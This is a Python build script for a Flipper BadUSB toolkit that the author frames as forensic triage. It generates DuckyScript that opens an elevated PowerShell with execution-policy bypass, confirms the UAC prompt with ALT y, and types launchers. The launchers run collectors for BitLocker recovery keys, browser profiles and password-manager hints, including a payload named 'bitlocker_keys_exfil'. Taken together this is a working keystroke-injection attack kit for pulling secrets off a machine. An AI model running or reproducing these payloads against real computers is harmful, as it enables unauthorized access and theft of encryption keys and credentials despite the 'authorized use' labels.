#!/usr/bin/env python3
"""Build Flipper / Momentum BadUSB payloads from the reviewed PowerShell sources.

HID-only plain DuckyScript: the Flipper types slow, human-auditable keystrokes
directly into an elevated PowerShell window. No -EncodedCommand / Base64 blobs
are used anywhere.

Collection writes to the BadUSB_MSC composite volume labeled BADUSBMSC.
The FAP presents HID and mass storage together; these scripts do not use
MASS_STORAGE_MOUNT, MASS_STORAGE_UMOUNT, or ATTACKMODE.

Reliability pacing (verified against BadUSB_MSC ducky_script_commands.c):
- DEFAULT_STRING_DELAY 25 pauses 25 ms between every typed character AND
  routes STRING/STRINGLN through BadUSB_MSC's non-blocking thread path so
  composite USB MSC traffic does not drop keystrokes.
- DEFAULT_DELAY 150 pauses 150 ms between every DuckyScript command.
- Long plain-text statements are split into <= 44-character STRING chunks with
  DELAY 150 after STRING chunks, explicit SPACE commands across whitespace cuts
  (safe against furi_string_trim), and DELAY 400 before ENTER.
"""

from __future__ import annotations

import re
import shutil
from pathlib import Path

ROOT = Path(__file__).resolve().parent
SRC = ROOT / "src"
PAYLOADS_DIR = ROOT / "payloads"
ATTACKMODE_DIR = ROOT / "attackmode"
LAUNCHERS_DIR = SRC / "launchers"

COMMON_BEGIN = "# --- begin common ---\n"
COMMON_END = "# --- end common ---\n"
COLLECTOR_BLOCK_RE = re.compile(
    r"(# --- begin collector: ([A-Za-z0-9_.-]+\.ps1) ---\n)(.*?)(# --- end collector: \2 ---\n)",
    re.DOTALL,
)

# Slow, conservative HID pacing for reliable typing over composite HID+MSC.
HID_DEFAULT_DELAY_MS = 150
HID_DEFAULT_STRING_DELAY_MS = 25
HID_CHUNK_WIDTH = 44
HID_CHUNK_DELAY_MS = 150
HID_LINE_ENTER_DELAY_MS = 400
HID_BETWEEN_LINES_DELAY_MS = 250
MSC_MOUNT_WAIT_MS = 45000
DISPLAY_INIT_WAIT_MS = 3000

# Marker comment separating the elevation header from typed PowerShell statements
# so round-trip verification can extract and compare the exact script lines.
PS_BODY_MARKER = "REM --- begin PowerShell payload (plain DuckyScript) ---"
PS_BODY_END_MARKER = "REM --- end PowerShell payload ---"

TITLES = {
    "00_forensic_triage_all.txt": "ONE-BUTTON forensic triage (all modules)",
    "01_bitlocker_keys.txt": "BitLocker status and protectors",
    "02_system_triage.txt": "System triage snapshot",
    "03_process_network.txt": "Process and network snapshot",
    "04_browser_paths.txt": "Browser profile path inventory (dir only)",
    "05_usb_pnp_history.txt": "USB and PnP registry history (reg query)",
    "06_crypto_hints.txt": "Crypto and password-manager hints",
    "07_time_skew.txt": "OS time, timezone, and w32tm skew",
    "bitlocker_keys_exfil.txt": "BitLocker key exfil (plain DuckyScript launcher)",
}

PAYLOADS = [
    "00_forensic_triage_all.txt",
    "01_bitlocker_keys.txt",
    "02_system_triage.txt",
    "03_process_network.txt",
    "04_browser_paths.txt",
    "05_usb_pnp_history.txt",
    "06_crypto_hints.txt",
    "07_time_skew.txt",
]

ASSEMBLED_COLLECTORS = [p.replace(".txt", ".ps1") for p in PAYLOADS] + ["bitlocker_keys_exfil.ps1"]

RETIRED_DUCKY = [
    "08_msc_mount_test.txt",
    "08_msc_mount_test_relative.txt",
    "08_msc_mount_test_forensic_suite_path.txt",
    "bitlocker_keys_exfil_embedded.txt",
]

HOST_WRITE_RE = re.compile(
    r"""(?ix)
    Users\\Public
    | \\Desktop\\
    # Start-Transcript is allowed only when it targets the fail-closed evidence
    # root transcript ($global:__transcript); any other transcript is a host write.
    | Start-Transcript(?!\s+-Path\s+\$global:__transcript\b)
    | \$env:TEMP
    | \$env:TMP
    | Out-File\s+[^$]
    | Tee-Object
    | New-Item\s+.*C:\\Users
    | Set-Content\s+C:
    | Add-Content\s+C:
    | BLKeys_debug
    """
)

# Plain PowerShell launcher: each non-comment line is a single self-contained
# statement (no multi-line braces, no backticks) so interactive PSReadLine never
# enters continuation mode and build_payloads.py emits plain DuckyScript verbatim.
LAUNCHER_TEMPLATE = r"""# Plain-text launcher for BADUSBMSC payload execution (no -EncodedCommand).
$ErrorActionPreference='SilentlyContinue'
$s=@(SCRIPT_NAMES);$d=$null;$r=$null
Write-Host 'Waiting up to 150s for BADUSBMSC...'
function Get-BadUsbDrive { try { $x = [IO.DriveInfo]::GetDrives() | Where-Object { $_.IsReady -and ($_.VolumeLabel + '').Trim() -eq 'BADUSBMSC' } | Select-Object -First 1; if ($x) { return $x.Name.TrimEnd('\') } } catch {}; try { $v = Get-Volume -FileSystemLabel 'BADUSBMSC' -ErrorAction SilentlyContinue | Select-Object -First 1; if ($v -and $v.DriveLetter) { return ([string]$v.DriveLetter).Trim().TrimEnd(':') + ':' } } catch {}; try { $w = Get-CimInstance Win32_LogicalDisk | Where-Object { $_.DeviceID -and (($_.VolumeName + '').Trim() -eq 'BADUSBMSC') } | Select-Object -First 1; if ($w) { return $w.DeviceID } } catch {}; return $null }
for ($i=0; $i -lt 150 -and -not $d; $i++) { $l = Get-BadUsbDrive; if ($l) { foreach ($n in $s) { foreach ($p in @(($l + '\payloads\' + $n), ($l + '\' + $n))) { if (Test-Path -LiteralPath $p) { $d = $p; $r = $l; break } }; if ($d) { break } } }; if (-not $d) { Start-Sleep -Seconds 1 } }
if (-not $d) { Write-Host 'FAIL: no BADUSBMSC payload. No host writes.'; Start-Sleep -Seconds 20; exit 2 }
try { Set-ExecutionPolicy Bypass -Scope Process -Force -ErrorAction SilentlyContinue } catch {}
$ErrorActionPreference='Stop'; try { & $d -EvidenceRoot ($r + '\Evidence') -ScriptPath $d } catch { if ($_.Exception.Message -match 'ExecutionPolicy|disabled|signed') { $ErrorActionPreference='SilentlyContinue'; & ([scriptblock]::Create((Get-Content -LiteralPath $d -Raw))) -EvidenceRoot ($r + '\Evidence') -ScriptPath $d } else { Write-Host ('FAIL: ' + $_.Exception.Message); Start-Sleep -Seconds 20; exit 1 } }
"""

PAYLOADS_README = """Copy this entire payloads folder to the root of the BADUSBMSC
volume presented by the BadUSB_MSC Flipper app.

ONE-TIME LAB STEP (required for 00-07 and bitlocker_keys_exfil):
1. Open Apps -> USB -> BadUSB MSC and wait for the Windows letter.
2. Copy this payloads folder to the volume root so you have
   BADUSBMSC:\\payloads\\00_forensic_triage_all.ps1 through
   07_time_skew.ps1 and bitlocker_keys_exfil.ps1.
3. Safely eject BADUSBMSC, then close the app so drive.img is saved.

After that, field runs can launch the matching .txt payload from
inside BadUSB MSC. If these scripts are missing, launchers fail
closed and write nothing on the host.

Copy by the Windows volume (long filenames). Do not rely on the
SD apps_data/badusb_msc/files/ 8.3 mirror for these names.

bitlocker_keys_display.txt does not write files; it only shows
keys on screen and does not need this folder.

The Flipper payloads are plain DuckyScript (no -EncodedCommand) and
HID-only. They do not use MASS_STORAGE_MOUNT. The virtual disk is
already mounted by the BadUSB_MSC app.

Authorized forensic use only.
"""

ATTACKMODE_README = """# ATTACKMODE variants retired

This suite is HID-only plain DuckyScript. The Flipper types into an elevated
PowerShell window without -EncodedCommand. Collection writes to the BadUSB_MSC
composite volume labeled BADUSBMSC.

Hak5 ATTACKMODE STORAGE and Momentum MASS_STORAGE_MOUNT are not used.
Stock Flipper / Momentum BadUSB is switchable (HID or MSC, not both).
True Twin Duck HID plus mass storage comes from the BadUSB_MSC FAP,
which already presents the disk before these keyboard payloads run.

Use the payloads in the parent folder from inside the BadUSB_MSC app.
"""


def active_ps_lines(ps1: str) -> list[str]:
    """Return non-empty, non-comment PowerShell statement lines."""
    out: list[str] = []
    for raw in ps1.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        out.append(line)
    return out


def validate_plain_ps_statements(name: str, statements: list[str]) -> None:
    if not statements:
        raise SystemExit(f"{name}: no executable PowerShell statements found")
    for idx, stmt in enumerate(statements, 1):
        if "`" in stmt:
            raise SystemExit(f"{name}:{idx} contains a backtick (unsafe across keyboard layouts): {stmt}")
        if "\t" in stmt:
            raise SystemExit(f"{name}:{idx} contains a tab character: {stmt}")
        for ch in stmt:
            if not (0x20 <= ord(ch) <= 0x7E):
                raise SystemExit(f"{name}:{idx} contains non-ASCII character {ch!r}: {stmt}")


def split_statement_tokens(stmt: str, width: int = HID_CHUNK_WIDTH) -> list[str]:
    """Split a statement into chunks and explicit ' ' space markers.

    Guarantees that no non-space chunk starts or ends with whitespace, because
    BadUSB_MSC calls furi_string_trim() on every script line.
    """
    tokens: list[str] = []
    pos = 0
    n = len(stmt)
    while pos < n:
        if stmt[pos] == " ":
            tokens.append(" ")
            pos += 1
            continue
        end = min(pos + width, n)
        # Prefer breaking on a space boundary if the full remainder doesn't fit.
        if end < n:
            space_idx = stmt.rfind(" ", pos + 1, end)
            if space_idx != -1:
                end = space_idx
        # Never end a chunk on a space; leave the space for the next iteration.
        while end > pos and stmt[end - 1] == " ":
            end -= 1
        chunk = stmt[pos:end]
        if not chunk:
            raise RuntimeError(f"failed to split statement at index {pos}: {stmt}")
        tokens.append(chunk)
        pos = end
    return tokens


def append_plain_ps_statements(lines: list[str], statements: list[str]) -> None:
    lines.append(PS_BODY_MARKER)
    for stmt_idx, stmt in enumerate(statements):
        tokens = split_statement_tokens(stmt, HID_CHUNK_WIDTH)
        if len(tokens) == 1 and tokens[0] != " ":
            lines.append("STRINGLN " + tokens[0])
        else:
            for tok_idx, tok in enumerate(tokens):
                if tok == " ":
                    # DEFAULT_DELAY already pauses after SPACE.
                    lines.append("SPACE")
                else:
                    lines.append("STRING " + tok)
                    if tok_idx < len(tokens) - 1:
                        lines.append(f"DELAY {HID_CHUNK_DELAY_MS}")
            lines.append(f"DELAY {HID_LINE_ENTER_DELAY_MS}")
            lines.append("ENTER")
        if stmt_idx < len(statements) - 1:
            lines.append(f"DELAY {HID_BETWEEN_LINES_DELAY_MS}")
    lines.append(PS_BODY_END_MARKER)


def elevation_header(lines: list[str], *, title: str, rem_extra: list[str], wait_for_msc: bool) -> None:
    lines.extend(
        [
            f"REM Forensic suite - {title}",
            *rem_extra,
            "REM Plain DuckyScript only (no -EncodedCommand). English UAC uses ALT y.",
            "REM Run after RAM capture when possible.",
            "",
            f"DEFAULT_DELAY {HID_DEFAULT_DELAY_MS}",
            f"DEFAULT_STRING_DELAY {HID_DEFAULT_STRING_DELAY_MS}",
            "",
        ]
    )
    if wait_for_msc:
        lines.extend(
            [
                "REM Wait for the BADUSBMSC volume to finish mounting BEFORE typing anything",
                f"DELAY {MSC_MOUNT_WAIT_MS}",
            ]
        )
    else:
        lines.extend(
            [
                "REM Wait for HID keyboard enumeration before opening Run dialog",
                f"DELAY {DISPLAY_INIT_WAIT_MS}",
            ]
        )
    lines.extend(
        [
            "ESCAPE",
            "DELAY 500",
            "ESCAPE",
            "DELAY 800",
            "GUI r",
            "DELAY 2000",
            "CTRL a",
            "DELAY 300",
            "BACKSPACE",
            "DELAY 300",
            "STRING powershell -NoP -ExecutionPolicy Bypass",
            "DELAY 1000",
            "CTRL-SHIFT ENTER",
            "DELAY 6000",
            "ALT y",
            "DELAY 6000",
            "CTRL c",
            "DELAY 500",
            "ENTER",
            "DELAY 500",
        ]
    )


def hid_common_rems() -> list[str]:
    return [
        "REM Authorized forensic use only. HID-only Flipper BadUSB (keyboard).",
        "REM Writes ONLY to the BadUSB_MSC volume labeled BADUSBMSC.",
        "REM Fail closed: if no BADUSBMSC volume with payloads appears, nothing is written on the host.",
        "REM Launch the BadUSB_MSC app first so the volume is already mounted.",
        "REM One-time lab step: copy the payloads folder onto BADUSBMSC, eject, close the app.",
        "REM The Flipper only types. It does not issue a Flipper mass-storage mount command.",
    ]


def make_plain_ducky(
    name: str,
    statements: list[str],
    *,
    title: str | None = None,
    rem_extra: list[str] | None = None,
    wait_for_msc: bool = True,
) -> str:
    use_title = title or TITLES[name]
    extra = rem_extra if rem_extra is not None else hid_common_rems()
    lines: list[str] = []
    elevation_header(lines, title=use_title, rem_extra=extra, wait_for_msc=wait_for_msc)
    append_plain_ps_statements(lines, statements)
    lines.extend(["DELAY 2000", ""])
    return "\n".join(lines)


def extract_plain_ps_from_ducky(text: str) -> list[str]:
    """Reconstruct the exact PowerShell statements typed by a plain DuckyScript payload."""
    in_body = False
    statements: list[str] = []
    current: list[str] = []
    for raw in text.splitlines():
        if raw == PS_BODY_MARKER:
            in_body = True
            continue
        if raw == PS_BODY_END_MARKER:
            if current:
                raise SystemExit("unterminated STRING statement before end marker")
            break
        if not in_body:
            continue
        if raw.startswith("STRINGLN "):
            if current:
                raise SystemExit("STRINGLN encountered while a STRING statement was open")
            statements.append(raw[len("STRINGLN ") :])
        elif raw.startswith("STRING "):
            current.append(raw[len("STRING ") :])
        elif raw == "SPACE":
            current.append(" ")
        elif raw == "ENTER":
            statements.append("".join(current))
            current = []
        elif raw.startswith("DELAY ") or raw.startswith("REM") or raw == "":
            continue
        else:
            raise SystemExit(f"unexpected command inside PowerShell body: {raw}")
    if not in_body:
        raise SystemExit("missing PowerShell body marker in DuckyScript")
    return statements


def assert_no_msc(name: str, text: str) -> None:
    for i, line in enumerate(text.splitlines(), 1):
        stripped = line.strip()
        if stripped.upper().startswith("REM"):
            continue
        upper = stripped.upper()
        for token in ("MASS_STORAGE_MOUNT", "MASS_STORAGE_UMOUNT", "ATTACKMODE"):
            if upper.startswith(token) or upper.startswith("STRING " + token) or upper.startswith("STRINGLN " + token):
                raise SystemExit(f"{name}:{i}: HID-only payload must not contain {token}")


def validate_ducky(name: str, text: str, expected_statements: list[str]) -> None:
    assert_no_msc(name, text)
    for i, line in enumerate(text.splitlines(), 1):
        stripped = line.strip()
        if not stripped or stripped.upper().startswith("REM"):
            continue
        if "-EncodedCommand" in line or " -Enc " in line or line.endswith(" -Enc"):
            raise SystemExit(f"{name}:{i}: must not use -EncodedCommand / -Enc: {line}")
        if "`" in line:
            raise SystemExit(f"{name}:{i}: backtick is forbidden in DuckyScript: {line}")
        for ch in line:
            if not (0x20 <= ord(ch) <= 0x7E):
                raise SystemExit(f"{name}:{i}: non-ASCII character {ch!r}: {line}")
        if line.startswith("STRING "):
            body = line[len("STRING ") :]
            if not body or body[0] == " " or body[-1] == " ":
                raise SystemExit(f"{name}:{i}: STRING payload has leading/trailing whitespace: {line!r}")
        if line.startswith("STRINGLN "):
            body = line[len("STRINGLN ") :]
            if not body or body[0] == " " or body[-1] == " ":
                raise SystemExit(f"{name}:{i}: STRINGLN payload has leading/trailing whitespace: {line!r}")

    for required in (
        f"DEFAULT_DELAY {HID_DEFAULT_DELAY_MS}",
        f"DEFAULT_STRING_DELAY {HID_DEFAULT_STRING_DELAY_MS}",
        "CTRL-SHIFT ENTER",
        "ALT y",
        "CTRL c",
    ):
        if required not in text:
            raise SystemExit(f"{name}: missing required DuckyScript line {required!r}")

    extracted = extract_plain_ps_from_ducky(text)
    if extracted != expected_statements:
        raise SystemExit(
            f"{name}: plain DuckyScript round-trip mismatch\n"
            f"expected ({len(expected_statements)} lines): {expected_statements}\n"
            f"got      ({len(extracted)} lines): {extracted}"
        )


def validate_ps(name: str, ps1: str) -> None:
    if HOST_WRITE_RE.search(ps1):
        raise SystemExit(f"{name}: possible host-disk write pattern found")
    for pat in (
        r"C:\\Users\\Public",
        r"C:\\Windows\\Temp",
        r"\\\\Temp\\\\",
        r"BLKeys_debug",
        r"Start-Transcript(?!\s+-Path\s+\$global:__transcript\b)",
    ):
        if re.search(pat, ps1, re.I):
            raise SystemExit(f"{name}: forbidden path/token {pat}")
    if "Get-EvidenceRoot" not in ps1 or "exit 2" not in ps1:
        raise SystemExit(f"{name}: missing fail-closed evidence mount logic")
    if "BADUSBMSC" not in ps1:
        raise SystemExit(f"{name}: collector must target volume label BADUSBMSC")
    if "GetPathRoot($PSScriptRoot)" in ps1:
        raise SystemExit(f"{name}: must not fall back to $PSScriptRoot drive (breaks fail-closed)")


def validate_no_host_writes(name: str, ps1: str) -> None:
    if HOST_WRITE_RE.search(ps1):
        raise SystemExit(f"{name}: possible host-disk write pattern found")
    for pat in (
        r"C:\\Users\\Public",
        r"C:\\Windows\\Temp",
        r"\\\\Temp\\\\",
        r"BLKeys_debug",
        r"Start-Transcript(?!\s+-Path\s+\$global:__transcript\b)",
        r"Out-File",
        r"Tee-Object",
        r"Set-Content",
        r"Add-Content",
    ):
        if re.search(pat, ps1, re.I):
            raise SystemExit(f"{name}: forbidden path/token {pat}")


def check_display_ps(name: str, ps1: str) -> None:
    for token in ("manage-bde", "PHOTO THIS WINDOW", "Start-Sleep", "RECOVERY PASSWORD SUMMARY"):
        if token not in ps1:
            raise SystemExit(f"{name}: missing required token {token}")
    if "WriteAllText" in ps1 or "New-Item" in ps1 or "FileStream" in ps1:
        raise SystemExit(f"{name}: display payload must not write files")
    if "300" not in ps1:
        raise SystemExit(f"{name}: expected a 300-second display sleep")


def format_ps_names(names: list[str]) -> str:
    return ", ".join("'" + n.replace("'", "''") + "'" for n in names)


def write_launcher(script_names: list[str], out_name: str) -> str:
    text = LAUNCHER_TEMPLATE.replace("SCRIPT_NAMES", format_ps_names(script_names))
    if "SCRIPT_NAMES" in text:
        raise SystemExit("launcher template substitution failed")
    path = LAUNCHERS_DIR / out_name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return text


def validate_launcher_ps(name: str, launch_ps: str, script_names: list[str]) -> list[str]:
    if "BADUSBMSC" not in launch_ps or "exit 2" not in launch_ps:
        raise SystemExit(f"{name} launcher missing fail-closed volume logic")
    if "DriveInfo" not in launch_ps or "FileSystemLabel" not in launch_ps or "Win32_LogicalDisk" not in launch_ps:
        raise SystemExit(f"{name} launcher must support DriveInfo, FileSystemLabel, and Win32_LogicalDisk")
    if "Users\\Public" in launch_ps or "Start-Transcript" in launch_ps:
        raise SystemExit(f"{name} launcher looks like it writes to the host")
    if "150" not in launch_ps:
        raise SystemExit(f"{name} launcher must wait 150 seconds for the volume")
    if "payloads" not in launch_ps:
        raise SystemExit(f"{name} launcher must run payloads\\\\ from BADUSBMSC")
    for script in script_names:
        if script not in launch_ps:
            raise SystemExit(f"{name} launcher must include {script}")
    statements = active_ps_lines(launch_ps)
    validate_plain_ps_statements(f"launcher:{name}", statements)
    return statements


def write_plain_ducky(
    ducky_name: str,
    statements: list[str],
    *,
    title: str | None = None,
    rem_extra: list[str] | None = None,
    wait_for_msc: bool = True,
) -> None:
    ducky = make_plain_ducky(
        ducky_name,
        statements,
        title=title,
        rem_extra=rem_extra,
        wait_for_msc=wait_for_msc,
    )
    validate_ducky(ducky_name, ducky, statements)
    out = ROOT / ducky_name
    out.write_text(ducky, encoding="ascii")
    typed_chars = sum(len(s) for s in statements)
    print(f"wrote {ducky_name}  bytes={out.stat().st_size}  statements={len(statements)}  typed_chars={typed_chars}")


def sync_blocks_into_collectors() -> None:
    """Sync src/common.ps1 AND every src/collect_*.ps1 into assembled collectors."""
    common_path = SRC / "common.ps1"
    if not common_path.is_file():
        raise SystemExit(f"missing {common_path}")
    common = common_path.read_text(encoding="utf-8")
    if not common.endswith("\n"):
        common += "\n"
    common_block = COMMON_BEGIN + common + COMMON_END

    for ps_name in ASSEMBLED_COLLECTORS:
        path = SRC / ps_name
        if not path.is_file():
            raise SystemExit(f"missing collector {path}")
        text = path.read_text(encoding="utf-8")
        if COMMON_BEGIN not in text or COMMON_END not in text:
            raise SystemExit(f"{ps_name}: missing common begin/end markers")
        start = text.index(COMMON_BEGIN)
        end = text.index(COMMON_END) + len(COMMON_END)
        new = text[:start] + common_block + text[end:]

        collector_matches = list(COLLECTOR_BLOCK_RE.finditer(new))
        if not collector_matches:
            raise SystemExit(f"{ps_name}: missing collector begin/end markers")

        def _replace_collector(match: re.Match[str]) -> str:
            header, coll_file, _body, footer = match.group(1), match.group(2), match.group(3), match.group(4)
            coll_path = SRC / coll_file
            if not coll_path.is_file():
                raise SystemExit(f"{ps_name}: referenced collector {coll_path} does not exist")
            body = coll_path.read_text(encoding="utf-8")
            if not body.endswith("\n"):
                body += "\n"
            return header + body + footer

        new = COLLECTOR_BLOCK_RE.sub(_replace_collector, new)
        if new != text:
            path.write_text(new, encoding="utf-8")
            print(f"synced common + collectors into {ps_name}")
        else:
            print(f"blocks already current in {ps_name}")


def sync_payloads_folder() -> None:
    PAYLOADS_DIR.mkdir(parents=True, exist_ok=True)
    for ps_name in ASSEMBLED_COLLECTORS:
        src = SRC / ps_name
        if not src.is_file():
            raise SystemExit(f"missing collector {src}")
        dest = PAYLOADS_DIR / ps_name
        shutil.copyfile(src, dest)
        print(f"copied payloads/{ps_name}")
    readme = PAYLOADS_DIR / "README.TXT"
    readme.write_text(PAYLOADS_README, encoding="ascii")
    print(f"wrote payloads/README.TXT  bytes={readme.stat().st_size}")


def retire_msc_artifacts() -> None:
    for name in RETIRED_DUCKY:
        path = ROOT / name
        if path.exists():
            path.unlink()
            print(f"removed {name}")
    ATTACKMODE_DIR.mkdir(parents=True, exist_ok=True)
    for path in sorted(ATTACKMODE_DIR.iterdir()):
        if path.is_file() and path.name != "README.md":
            path.unlink()
            print(f"removed attackmode/{path.name}")
    readme = ATTACKMODE_DIR / "README.md"
    readme.write_text(ATTACKMODE_README, encoding="ascii")
    print(f"wrote attackmode/README.md  bytes={readme.stat().st_size}")


def main() -> int:
    retire_msc_artifacts()
    sync_blocks_into_collectors()

    for ps_name in ASSEMBLED_COLLECTORS:
        collector = SRC / ps_name
        validate_ps(ps_name, collector.read_text(encoding="utf-8"))

    sync_payloads_folder()

    for ducky_name in PAYLOADS:
        ps_name = ducky_name.replace(".txt", ".ps1")
        launch_ps = write_launcher([ps_name], ps_name)
        statements = validate_launcher_ps(ps_name, launch_ps, [ps_name])
        write_plain_ducky(ducky_name, statements, wait_for_msc=True)

    exfil_names = ["bitlocker_keys_exfil.ps1", "01_bitlocker_keys.ps1"]
    launch_ps = write_launcher(exfil_names, "bitlocker_keys_exfil.ps1")
    statements = validate_launcher_ps("bitlocker_keys_exfil.ps1", launch_ps, exfil_names)
    write_plain_ducky(
        "bitlocker_keys_exfil.txt",
        statements,
        title=TITLES["bitlocker_keys_exfil.txt"],
        rem_extra=[
            "REM Authorized forensic use only. HID-only Flipper BadUSB (keyboard).",
            "REM Writes ONLY to the BadUSB_MSC volume labeled BADUSBMSC.",
            "REM Fail closed: if no BADUSBMSC volume with payloads appears, nothing is written on the host.",
            "REM Runs payloads\\bitlocker_keys_exfil.ps1, or payloads\\01_bitlocker_keys.ps1 if that is missing.",
            "REM One-time lab step: copy the payloads folder onto BADUSBMSC, eject, close the app.",
            "REM Launch the BadUSB_MSC app first so the volume is already mounted.",
            "REM The Flipper only types. It does not issue a Flipper mass-storage mount command.",
        ],
        wait_for_msc=True,
    )

    display_src = SRC / "bitlocker_keys_display.ps1"
    if not display_src.is_file():
        raise SystemExit(f"missing source {display_src}")
    display_ps = display_src.read_text(encoding="utf-8")
    validate_no_host_writes("bitlocker_keys_display.ps1", display_ps)
    check_display_ps("bitlocker_keys_display.ps1", display_ps)
    display_statements = active_ps_lines(display_ps)
    validate_plain_ps_statements("bitlocker_keys_display.ps1", display_statements)
    write_plain_ducky(
        "bitlocker_keys_display.txt",
        display_statements,
        title="Display BitLocker keys for photographic documentation",
        rem_extra=[
            "REM Authorized forensic use only. HID-only Flipper BadUSB (keyboard).",
            "REM Shows manage-bde status, protectors, and recovery password summary in an elevated window.",
            "REM No mass storage and no file writes. Photograph the window; it stays open 5 minutes.",
        ],
        wait_for_msc=False,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
